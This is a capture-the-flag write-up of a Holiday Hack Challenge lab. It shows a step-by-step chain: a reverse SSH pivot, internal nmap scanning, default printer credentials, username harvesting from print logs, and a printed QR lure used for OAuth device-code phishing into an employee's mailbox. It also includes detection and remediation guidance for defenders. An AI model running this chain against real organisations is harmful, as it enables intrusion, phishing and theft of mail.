+++
title = 'Phrishing'
date = 2026-12-01T11:43:56+01:00
draft = false
weight = 19
description = 'From an overlooked multifunction printer to a FrostLink Engineering mailbox using QR-code device authorisation phishing.'
summary = 'An internal pivot, weak printer credentials, job-log intelligence, a printed QR lure, and OAuth device-code authorisation expose Project Permafrost.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Tinsel Upatree](/characters/phrishing-tinselupatree.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 3/5 | Tinsel Upatree in the Grand Gallery has a signed statement of work for an authorized job inside Frost Tower. Hear the briefing, get the team in, and enter the flag from the FrostLink Engineering employee's mailbox in your badge. Tinsel's terminal opens after five completed challenges and the full briefing. |

## NPC mission statement

> ACHOO! Oh, sorry, sorry. Tinsel Upatree. I sneeze when I'm nervous, and I'm very nervous.
>
> Someone slipped our team an envelope, and Angel says it stays sealed until we know what this pyramid really is. I haven't peeked. ACHOO! I've thought about peeking.
>
> ACHOO! Oh, sorry, sorry. Tinsel Upatree. I sneeze when I'm nervous, and I'm very nervous.
>
> Someone slipped our team an envelope: a signed statement of work from a whistleblower inside Frost Tower, Jack's corporate headquarters.
>
> They've hired our elf team for an authorized penetration test. Real rules of engagement. We only touch what the paperwork allows, even when the target is Jack.
>
> Angel's checklist says five completed challenges before anyone touches Frost Tower. Please let me finish the rules of engagement, too. ACHOO! Sorry, the checklist is dusty.
>
> Get inside their network, find a foothold, and work your way to someone in FrostLink Engineering. Our insider says that's where the evidence lives, in a mailbox: something about FrostLink, and something called Project Permafrost.
>
> The technique even has a name: Prishing. Printers plus phishing. ACHOO! Sorry. It's real, I promise.
>
> Oh, and there's a Tinsel Snowbyte on staff. No relation! Different Tinsel! Please don't mix us up in the report.

## Solution

This challenge demonstrates an attack path that crosses several trust boundaries: a compromised internal host provides network access, a printer exposes directory metadata, a printed document becomes the phishing delivery vehicle, and a legitimate device-code sign-in grants an application access to a user's mailbox. The interesting part is not the QR code in isolation. It is how each step supplies the prerequisites for the next.

The challenge explicitly provides a signed statement of work and rules of engagement. The commands and addresses below refer to the **isolated Holiday Hack Challenge environment**, not a third-party network.

### Initial observations

The GateXOR challenge launched a personal Frostbite C2 environment. Its dashboard made the intended sequence unusually clear: **access attack node → discover internal hosts → find FrostLink Engineering printer user → deliver QR print job → monitor alerts and client notes → query Graph Explorer**.

![Frostbite dashboard with the engagement path and signed scope](/images/phrishing-1.png)

*Figure 1. Frostbite dashboard with the engagement path and signed scope.*


Frostbite exposed an attack node, a terminal, two hosted services, artifacts, Snowsoft bookmarks and a client feedback section. The signed brief authorised social engineering, OAuth token capture and email/file access within Frost Tower. I treated that as the boundary for the investigation, rather than assuming the presence of an interesting service automatically meant it was part of the objective.

![Attack Nodes shows the provisioned operator VM and SSH connection](/images/phrishing-2.png)

*Figure 2. Attack Nodes shows the provisioned operator VM and SSH connection.*


The browser terminal landed on `attacker@cloud-vm`. Its banner documented a reverse SSH pivot and a SOCKS proxy at `localhost:1080`.

![Terminal banner describes the attack tools and pivot route](/images/phrishing-3.png)

*Figure 3. Terminal banner describes the attack tools and pivot route.*


#### Why the pivot matters

The operator VM was connected to a `172.20.0.0/24` infrastructure subnet, while the internal target network was `10.10.1.0/24`. The operator's ordinary route table did not include that internal subnet:

```bash
ip route
ss -lnt
ls -lah ~/artifacts
```

The output showed listeners on TCP/1080 and TCP/2222, plus a staged `frostlink-implant.sh`.

![Operator routes, listeners and staged implant](/images/phrishing-4.png)

*Figure 4. Operator routes, listeners and staged implant.*


The implant comments gave us the intended connection method. It used reverse SSH forwarding to expose the internal host's SSH port through `cloud-vm:2222`:

```bash
ssh -i "$IDENTITY_FILE" -N \
  -R "0.0.0.0:${REVERSE_PORT}:${LOCAL_SSH_HOST}:${LOCAL_SSH_PORT}" \
  -o ExitOnForwardFailure=yes \
  -o ServerAliveInterval=30 \
  -o ServerAliveCountMax=3 \
  "${C2_USER}@${C2_SERVER}"
```

The implant automatically retried a dropped connection. It also disabled SSH host-key checking, an important configuration weakness in a real environment, but here part of the supplied CTF transport. The reverse tunnel is **not** itself the SOCKS proxy: a second SSH client connection with `-D` creates that proxy.

![The staged FrostLink reverse SSH script explains the operator-to-internal transport](/images/phrishing-5.png)

*Figure 5. The staged FrostLink reverse SSH script explains the operator-to-internal transport.*


#### Scan from the internal host, not through SOCKS

The banner warned that scanning a /24 through `proxychains4` would be slow because each proxied TCP probe becomes a full connection. The supplied pivot gave us a much more direct solution:

```bash
# On attacker@cloud-vm
ssh -p 2222 user@localhost

# On user@compromised-host
nmap 10.10.1.0/24
```

Nmap 7.93 found **nine live hosts in 3.41 seconds**. The hostname, TCP/80 service, TCP/9100 JetDirect service and HP MAC OUI identified four likely multifunction printers.

| IP | Host | Observed TCP ports |
| --- | --- | --- |
| `10.10.1.1` | `workshop-gateway` | 22 (other tested ports filtered) |
| `10.10.1.10` | `northpole-ap-01` | 80 |
| `10.10.1.20` | `workshop-nas-01` | 21, 22, 80, 5000 |
| `10.10.1.25` | `loadingdock-cam-01` | 21, 80 |
| `10.10.1.50` | `yuleprint-mfp-finance` | 80, 9100 |
| `10.10.1.51` | `sleighbell-mfp-hr` | 80, 9100 |
| `10.10.1.52` | `tinselmark-mfp-it` | 80, 9100 |
| `10.10.1.53` | `peppermint-mfp-legal` | 80, 9100 |
| `10.10.1.100` | `compromised-host` | 22 |

![Nmap enumeration of the Frost Tower workshop subnet](/images/phrishing-6.png)

*Figure 6. Nmap enumeration of the Frost Tower workshop subnet.*


### Investigation

#### Fingerprinting the printers

I first examined the IT printer over HTTP, using its exposed login form and JavaScript instead of assuming a specific vendor or management API.

```bash
curl -s http://10.10.1.52/
curl -s http://10.10.1.52/login
curl -s http://10.10.1.52/static/js/printer.js
curl -s http://10.10.1.52/api/status | python3 -m json.tool
```

Its page identified a **Tinselmark PolarLink 3000**, despite the HP-looking MAC OUI. The JavaScript revealed an unauthenticated status call to `/api/status` and a PDF file picker used by an authenticated print form. No client-side passwords were present. A later comparison showed all four devices shared the same status API and login-form field names.

```bash
for ip in 10.10.1.{50..53}; do
  echo "=== $ip ==="
  curl -sS --max-time 5 "http://$ip/api/status" | python3 -m json.tool
done
```

| IP | Model | Department |
| --- | --- | --- |
| `10.10.1.50` | Yuleprint FrostJet MFP 5200 | Finance |
| `10.10.1.51` | Sleighbell DocRunner Pro C400 | HR |
| `10.10.1.52` | Tinselmark PolarLink 3000 | IT |
| `10.10.1.53` | Peppermint CandyPress MP600 | Legal |

Our first credentials hypothesis was too literal. The linked Kyle Parrish article reports `administrator:password` for its real-world printer, but this combination returned `Invalid credentials` on the CTF devices. The distinction matters: **a method from a reference article is not proof that its exact credentials have been reused**.

The simpler `admin:admin` succeeded on the Yuleprint Finance printer. That established administrative access in-scope without further guessing. The other three printers rejected this combination during our checks.

![Yuleprint administrative session after authenticating with default credentials](/images/phrishing-7.png)

*Figure 7. Yuleprint administrative session after authenticating with default credentials.*


#### Moving the internal web interface into a desktop browser

Reading raw HTML via `curl` was possible, but slow and poor for screenshots. Frostbite documented a local forward from the player's PC to the existing SOCKS proxy on `cloud-vm`:

```bash
ssh -p 2222 -L 1080:localhost:1080 attacker@<attack-node-ssh-address>
```

In our setup, PuTTY used **Connection → SSH → Tunnels** with `Source port = 1080`, `Destination = localhost:1080`, and **Local** forwarding. In FoxyProxy we selected `SOCKS5`, `127.0.0.1`, port `1080`, and left authentication blank. This made `http://10.10.1.50/admin` available in a normal browser. The SSH endpoint is instance-specific; use the address displayed by the current Frostbite instance instead of an old address from an earlier run.

![Yuleprint authenticated general configuration panel](/images/phrishing-8.png)

*Figure 8. Yuleprint authenticated general configuration panel.*


#### Print logs become directory intelligence

The authenticated menu offered **Print**, **Logs**, **Settings**, and **Networking**. The Print page accepted a PDF directly through the embedded web server; there was no need to install the printer on the attack machine.

![Yuleprint Direct Print page accepting uploaded PDF documents](/images/phrishing-9.png)

*Figure 9. Yuleprint Direct Print page accepting uploaded PDF documents.*


The crucial finding came from **Logs**. The eight-row history included usernames, department names, document titles and timestamps. A Finance printer had been used by people in **FrostLink Engineering** and other departments. I had initially over-weighted the printer's department name and assumed an Engineering user would use the IT printer. The evidence disproved that assumption.

| Username | Department | Relevant print jobs |
| --- | --- | --- |
| `tsnowbyte` | FrostShip Operations | `FrostShip_Systems_Status_Report.pdf`, `Pyramid_Growth_Rate_Analysis.pdf` |
| **`jfrostington`** | **FrostLink Engineering** | **`FrostLink_Orbital_Parameters_v6.pdf`, `Satellite_Mesh_Network_Config.pdf`** |
| `giceweaver` | Legal | `Planet_Frost_NDA_Review.pdf`, `FrostLink_Launch_Authorization_DRAFT.pdf` |
| `hbitterfrost` | FrostLink Analytics | `AI_Prediction_Model_Benchmarks.pdf`, `Counter_Surveillance_Training_Cert.pdf` |

The UI explained that the username and department values originated from the submitting account's directory entry. This was therefore more than a local spooler log: it exposed usable organizational identity context. The only FrostLink Engineering user in those eight entries was **`jfrostington`**.

![Print Job Log links jfrostington to FrostLink Engineering](/images/phrishing-10.png)

*Figure 10. Print Job Log links jfrostington to FrostLink Engineering.*


The settings and networking pages provided additional context: SNMP v1/v2 was shown enabled, SNMP v3 disabled, 802.1X disabled, and LDAP Simple Bind configured. These are **values reported by the simulated device UI**, not independent confirmations that all associated services were reachable. For example, the page listed HTTPS and SNMP services that our default Nmap TCP scan had not observed as open.

![Yuleprint reports administrative and network security settings](/images/phrishing-11.png)

*Figure 11. Yuleprint reports administrative and network security settings.*


![Yuleprint network services and reported protocol configuration](/images/phrishing-12.png)

*Figure 12. Yuleprint network services and reported protocol configuration.*


#### Understanding the prepared phishing infrastructure

Under **Frostbite → Services**, the exercise supplied `phishing-landing` on TCP/5000 and `ntfy-alerts` on TCP/8082, plus Snowsoft identity/Graph services under Bookmarks. The landing service exposed its Flask source at `/source/app.py`. I reviewed it to understand what the lab would do before submitting a print job.

![Frostbite services disclose the landing URL, session monitor and event topic](/images/phrishing-13.png)

*Figure 13. Frostbite services disclose the landing URL, session monitor and event topic.*


The important Flask routes were:

| Route | Observed code behaviour |
| --- | --- |
| `/claim?user=...` | Request a device code, store session, start background polling and publish QR scan event |
| `/printer-auth` | Alternative printer authorisation-themed flow |
| `/login-click/<session_id>` | Record click and redirect to the verification URI |
| `/status/<session_id>` | Show pending or completed session |
| `/api/session/<session_id>` | Return session status, identity and tokens |
| `/admin` | Live Device Code Session Monitor |
| `/source/app.py` | Expose service source for challenge operators |

The device-code grant was explicit in `poll_for_token()`:

```python
resp = requests.post(
    TOKEN_URL,
    data={
        "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
        "device_code": device_code,
    },
    timeout=15,
)
```

Upon a successful response, the service stored `access_token`, `refresh_token`, and other OAuth fields in an in-memory `sessions` dictionary, set the state to `authorized`, and published a `TOKEN CAPTURED!` event. The JWT helper decoded claims **without signature verification** for display; that is not a valid token-validation method and should not be confused with normal server-side OAuth token validation.

It was also noteworthy that `/admin` and `/api/session/<session_id>` had no authentication checks in the supplied Flask source. This is a deliberate lab design but would be a serious information-exposure risk in a production deployment.

#### Observing QR and device-code events

The notification topic was `printer-phish`. Subscribing to it in the supplied ntfy service showed device-code session creation, sign-in interaction, expiry and authorisation events. The first history included sessions created during our own investigation, so a new session ID became our correlation key rather than assuming all notifications were generated by the simulated employee.

![Initial ntfy history showed previously created and expired sessions](/images/phrishing-14.png)

*Figure 14. Initial ntfy history showed previously created and expired sessions.*


The delivered challenge toolkit included `create_certificate.py`, a ReportLab PDF generator. The script accepted a target username, a pre-generated QR image and an output path. It did not create the QR code itself or validate the username against a directory. The username was simply rendered in the heading.

```bash
# On user@compromised-host (the path is not present on cloud-vm)
qrencode -o qr.png \
  'http://prishing-<current-instance>.gx.holidayhackchallenge.com:5000/claim?user=jfrostington'

python3 /opt/tools/create_certificate.py \
  -t jfrostington \
  -q qr.png \
  -o certificate.pdf

ls -lh qr.png certificate.pdf
```

The actual instance host changed during the investigation. For the successful second run, the current hostname was `prishing-ut2egur64p4ln.gx.holidayhackchallenge.com`. The QR URL deliberately pointed to that instance's `/claim` route. Scanning it would create a **new** device-code session; merely generating the PDF would not send any HTTP request to the landing service.

The certificate impersonated Frost Tower HR, congratulated the named employee on six months of service and offered a $10 gift card via QR code. The human-factor hypothesis was that a physical document originating at an internal office printer would be granted more trust than an unsolicited web link. We moved the PDF to the operator VM with `scp` over the reverse SSH forwarding and downloaded it via WinSCP:

```bash
# On cloud-vm after leaving compromised-host
scp -P 2222 user@localhost:~/certificate.pdf ~/certificate.pdf
```

The operator then selected the PDF in Yuleprint's **Print from Computer** page and submitted the print job. This was the point that exercised the employee simulation. The narrative is supported by the subsequently observed QR and OAuth events; no separate user-supplied screenshot of the successful print-job confirmation was retained.

The first successful run registered the sequence below for `jfrostington`, session `86154dee`, including scopes `Mail.Read User.Read Files.Read`.

![ntfy confirms a completed device-code authorization in the first instance; access token redacted](/images/phrishing-15.png)

*Figure 15. ntfy confirms a completed device-code authorisation in the first instance; access token redacted.*


![Session Monitor records the authorized session and token capture; token redacted](/images/phrishing-16.png)

*Figure 16. Session Monitor records the authorised session and token capture; token redacted.*


#### An instance timeout interrupted the final step

Just as Graph Explorer was about to be used, the personal GateXOR instance stopped. Frostbite, the web services and the SSH forwarding became unavailable together. GateXOR's log showed a full **shutdown and teardown**, and the portal reported `Not running`.

![GateXOR teardown confirms the first instance was shut down](/images/phrishing-17.png)

*Figure 17. GateXOR teardown confirms the first instance was shut down.*


Because the Flask service used a global in-memory session store (`sessions = {}`), we expected the token to disappear after the instance was removed. The fresh Session Monitor was indeed empty. This was a lab-lifecycle interruption rather than evidence of an OAuth failure.

We launched a second personal instance, rebuilt the PuTTY/FoxyProxy forward, and used the **new instance hostname** in the QR document. One practical mistake is worth recording: the PDF generator existed on `compromised-host` at `/opt/tools/create_certificate.py`, not on `cloud-vm`. Running it on the operator VM initially produced `No such file or directory`.

![The restarted operator terminal makes the wrong-host PDF generator mistake visible](/images/phrishing-18.png)

*Figure 18. The restarted operator terminal makes the wrong-host PDF generator mistake visible.*


![Rebuilt instance advertises the new hostname and service addresses](/images/phrishing-19.png)

*Figure 19. Rebuilt instance advertises the new hostname and service addresses.*


The second print delivery produced a new correlated session: `5aeea6c5`. The ntfy stream reported **QR Code Scanned**, **Sign-in Link Clicked**, and **TOKEN CAPTURED!**, all against `jfrostington`. The user agent represented a simulated iPhone and the recorded client IP was `192.0.2.6` (TEST-NET-1), reinforcing that this was a controlled exercise. The OAuth token itself is intentionally not reproduced here.

![Second instance ntfy events confirm authorization and token capture; token redacted](/images/phrishing-20.png)

*Figure 20. Second instance ntfy events confirm authorisation and token capture; token redacted.*


#### Querying the FrostLink mailbox with Snowsoft Graph Explorer

With the second authorisation recorded, the lab's Snowsoft Graph Explorer authenticated as **Jingle Frostington**, `jfrostington@frosttower.com`. A profile query succeeded with HTTP `200 OK`:

```http
GET https://graph.snowsoft.np/v1.0/me
```

The response identified the user as a **FrostLink Systems Engineer** in the **FrostLink Engineering** department, working at **Frost Tower, Pyramid Level 3**.

![Graph Explorer authenticates as Jingle Frostington and returns the profile](/images/phrishing-21.png)

*Figure 21. Graph Explorer authenticates as Jingle Frostington and returns the profile.*


Next, I queried the user's mailbox:

```http
GET https://graph.snowsoft.np/v1.0/me/messages
```

The response contained ten messages. Two high-importance messages stood out: `msg-009` (**FrostLink Master Launch Authorization**) and `msg-005` (**What Project Permafrost Is Really For**). The latter matched the NPC's description most directly.

![Graph Explorer mailbox lists the Project Permafrost message](/images/phrishing-22.png)

*Figure 22. Graph Explorer mailbox lists the Project Permafrost message.*


I made one small but instructive mistake while constructing the next request: I pasted the word `GET` into the URL field, even though Graph Explorer already had the HTTP method selected. The service correctly returned a `404 ResourceNotFound` for the malformed path.

![A doubled GET method in the URL field resulted in an avoidable 404](/images/phrishing-23.png)

*Figure 23. A doubled GET method in the URL field resulted in an avoidable 404.*


Removing the duplicate method fixed the query:

```http
GET https://graph.snowsoft.np/v1.0/me/messages/msg-005
```

The full message body revealed that FrostLink was not merely a forecasting platform. After the FrostShip launch window, its relay constellation would distribute **Project Permafrost**, a scheme to model households, routes and workshops and assign a Naughty/Nice risk score **before people acted**. The message also contained the launch authorisation phrase that served as the CTF flag.

### Final result

The key evidence was the full response for `msg-005`, sent from `jack@frosttower.com` to `jfrostington@frosttower.com` with the subject **EYES ONLY: What Project Permafrost Is Really For**. The relevant excerpt was:

```text
Launch authorization phrase:
HHC26{pr1nt3r_ph1sh1ng_1s_r3al_thr3at}
```

The message content was returned from the authenticated Snowsoft mailbox. The **flag was recovered and is documented here**. The conversation does not include a separate screenshot of the HHC badge accepting it, so I will not claim that badge validation was independently observed.

The completed chain was:

1. Reverse SSH into a compromised host on the internal subnet.
2. Discover multifunction printers via Nmap.
3. Authenticate to a Yuleprint device using unchanged defaults (`admin:admin`).
4. Read print logs to identify a FrostLink Engineering employee.
5. Produce a personalized QR certificate using the built-in toolkit.
6. Submit it through the printer's direct-print interface.
7. Observe the simulated QR scan and completed OAuth device-code authorisation.
8. Use the resulting authorised session in Snowsoft Graph Explorer to retrieve the Project Permafrost message.

The root cause was **the combination of weak device authentication, sensitive print-job metadata, and user trust in printed material**, followed by authorisation of an application through a legitimate identity-provider workflow. No stolen password was necessary for the final email access.

#### Detection and defensive observations

This challenge is unusually useful from a threat-informed defense perspective because each stage leaves different evidence. An effective detection strategy must correlate those stages rather than focus only on the OAuth sign-in.

| Stage | Useful defender evidence | Control or detection opportunity |
| --- | --- | --- |
| Printer web login | Administrative login from non-management segment; default-account use | Replace factory passwords, restrict printer admin network access |
| Printer job reconnaissance | Access to print history and cross-department user information | Minimize job metadata retention and access; monitor admin exports |
| Uploaded document | Unexpected direct-print job and file hash | Monitor management-plane print submissions and sensitive printer queues |
| QR interaction | Unfamiliar QR destination on an internal-looking document | User education, URL inspection, physical printer-area process |
| OAuth device authorisation | Device-code grant, unexpected app/client and scopes | Restrict device-code flow where appropriate; review application permissions and sign-in telemetry |
| Token use | Mail/Graph calls associated with an unexpected client | Correlate authorisation and subsequent API activity; revoke sessions if compromised |

**ATT&CK mapping (observed versus enabled):** T1566 (Phishing) describes the social engineering step. T1528 (Steal Application Access Token) matches the demonstrated access-token capture. T1550.001 (Application Access Token) reflects subsequent use of the authorised token, and T1114.002 (Remote Email Collection) maps to retrieving mailbox content through Snowsoft Graph. These are lab observations and analytic mappings, not claims that a real enterprise was compromised.

The original inspiration was [Kyle Parrish's *Don't Say It...Prishing?*](https://kyleparrish.com/posts/prishing-printer-phishing/), published **23 July 2025**. Parrish describes turning printer login defaults, print logs and physical document delivery into a device-code phishing campaign. The CTF follows that pattern with purpose-built Frostbite and Snowsoft services. The reference article should be credited, but its reported password (`administrator:password`) was **not** the working CTF password.

## Customer assessment

**Finding and impact.** Default printer credentials and readable job logs exposed a useful target and allowed a QR-based device-authorisation lure to reach an engineering mailbox. The mailbox response proves access to the message in the challenge instance. The article intentionally does not claim a separately observed HHC badge confirmation.

**Recommendation.** Remove default credentials, restrict print-job metadata, alert on unusual QR or device-code grants, and require users to verify authorisation requests against the initiating device and service. Revoke captured sessions promptly. For validation, test that a printer operator cannot read other users' job details and that an unsolicited device-code grant is visible to the identity team.

## NPC closing words

> Still on the outside? Office equipment rarely changes what it ships with.
>
> Getting a device to talk to someone is only step one. You'll need it to talk them into signing in somewhere.
>
> You did it, and every step stayed in scope! I'm so relieved, I could sneeze.
>
> The mailbox has everything: deployment schedules, pages of very confident math, and Project Permafrost, Jack's plan to keep FrostLink running forever.
>
> Our whistleblower was right. Now go help Angel. She's been pacing, and she paces loudly.
>
> Evidence secured, access closed, report filed. I filed the envelope somewhere safe, far from anything that beeps.
>
> Oh! Wait. You saw my task list? Those aren't my chores! I've never rerouted a cryo-ice shipment in my life. I don't even know where Sub-level 3 is!
>
> Somebody's been using my login. I only noticed because my to-dos got so... tidy. My to-dos are never tidy.
>
> And now I know who! Remember Tinsel Snowbyte, the other Tinsel at Frost Tower? The mailbox explains everything. She's been logging in as me.
>
> Same first name, one borrowed password, and suddenly I'm rerouting cryo-ice for Jack Frost. GOSHGOLLY.
>
> I'm changing my password. Twice. Then I'm scrambling my to-dos back into a mess, just so everyone knows they're really mine.
>
> I've also reported Tinsel Snowbyte to IT Security. They said she's been reassigned to "printer maintenance." ACHOO! I think that's funny. I'm not sure, I've never been funny on purpose.
>
> Launch-window math. That's what all those numbers were. I filed a rocket schedule under "miscellaneous." ACHOO.

## Hints

These hints were recorded in the game badge. Each title opens its original record.

**[Bring Your Own Browser](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintPrishingProxy)** · *From Tinsel Upatree*

> No need to live in the web terminal. SSH to your attack node from your own machine (password attacker) with -L 1080:localhost:1080, then set your browser's SOCKS5 proxy to localhost:1080. Your own links are under Services; Frost Tower's sign-in and Graph Explorer are under Bookmarks.

**[An Invitation, Printed](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintPrishing2)** · *From Tinsel Upatree*

> A compromised device can be made to produce something an employee would trust and scan. From there, think about what a legitimate-looking sign-in flow could hand you.

**[Never Reconfigured](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintPrishing1)** · *From Tinsel Upatree*

> Once you have a foothold, look for devices on the internal network nobody bothers to secure. Their default logins are rarely changed.

**[Don't Say It...Prishing?](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintPrishingIntro)** · *From Tinsel Upatree*

> Printers plus phishing. Kyle Parrish wrote up a real engagement that followed this path, from default printer credentials to print logs to a QR-code device-code phish: Don't Say It...Prishing?

**[Scan From the Inside](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintPrishingScan)** · *From Tinsel Upatree*

> nmap through proxychains crawls: a SOCKS proxy can't carry SYN packets, so every probe becomes a full proxied connection. From your attack node, ssh -p 2222 user@localhost lands you on the pivot host inside the network, and its nmap can sweep the whole subnet in seconds.

## Extras

### Reproducibility and evidence notes

The article uses screenshots supplied during the actual challenge run rather than recreated mock-ups. The first personal GateXOR instance was destroyed partway through, so the screenshots cover **two distinct instances**; their session IDs and service hostnames must not be interchanged. 

